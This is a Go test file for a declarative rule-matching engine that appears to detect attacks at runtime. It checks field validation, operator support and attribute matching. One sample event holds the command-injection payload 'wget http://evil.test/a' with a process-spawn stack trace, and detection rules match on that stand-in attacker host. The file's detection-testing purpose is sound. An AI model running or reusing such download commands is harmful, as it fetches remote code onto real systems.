package declarative

import "testing"

func TestValidateAndMatchDeclarativePredicates(t *testing.T) {
	if !IsField("arg.contains") || !IsField("stack.prefix") || !IsField("request.header.x-forwarded-for") || !IsField("request.param.cmd") || !IsField("request.correlated") {
		t.Fatalf("expected all declarative fields to be recognized")
	}
	if IsField("unknown.field") {
		t.Fatalf("expected unknown.field to be rejected")
	}
	if err := ValidatePredicate("request.correlated", "==", "maybe"); err == nil {
		t.Fatalf("expected non-boolean request.correlated to fail validation")
	}
	if err := ValidatePredicate("stack", "ends_with", "Foo"); err == nil {
		t.Fatalf("expected unsupported stack operator to fail validation")
	}
	if err := ValidatePredicate("arg.matches", "==", "[unclosed"); err == nil {
		t.Fatalf("expected invalid regex to fail validation")
	}

	attrs := map[string]any{
		"payload":                "wget http://evil.test/a",
		"stack":                  []string{"com.acme.rpc.Handler.invoke", "java.lang.ProcessImpl.start"},
		"request.uri":            "/api/v1/export/run",
		"request.header.x-token": "canary-1",
		"request.correlated":     "true",
	}
	if !MatchAttributes("arg.contains", "==", "evil.test", nil, "", attrs) {
		t.Fatalf("expected arg.contains match")
	}
	if !MatchAttributes("stack.prefix", "==", "com.acme.rpc.", nil, "", attrs) {
		t.Fatalf("expected stack.prefix match")
	}
	if !MatchAttributes("request.uri", "starts_with", "/api/v1/export", nil, "", attrs) {
		t.Fatalf("expected request.uri starts_with match")
	}
	if !MatchAttributes("request.header.x-token", "==", "canary-1", nil, "", attrs) {
		t.Fatalf("expected header match")
	}
	if !MatchAttributes("request.correlated", "==", "true", nil, "", attrs) {
		t.Fatalf("expected request.correlated match")
	}
	if MatchAttributes("arg", "not_contains", "evil.test", nil, "", attrs) {
		t.Fatalf("expected arg not_contains to return false")
	}
}

func TestQuotedConjunctionInRule(t *testing.T) {
	compiled, err := CompileRule(`arg contains "research && reports" && request.uri == "/reports"`, "declarative", "log", nil)
	if err != nil || len(compiled) != 2 || compiled[0].Value != "research && reports" {
		t.Fatalf("%+v %v", compiled, err)
	}
}
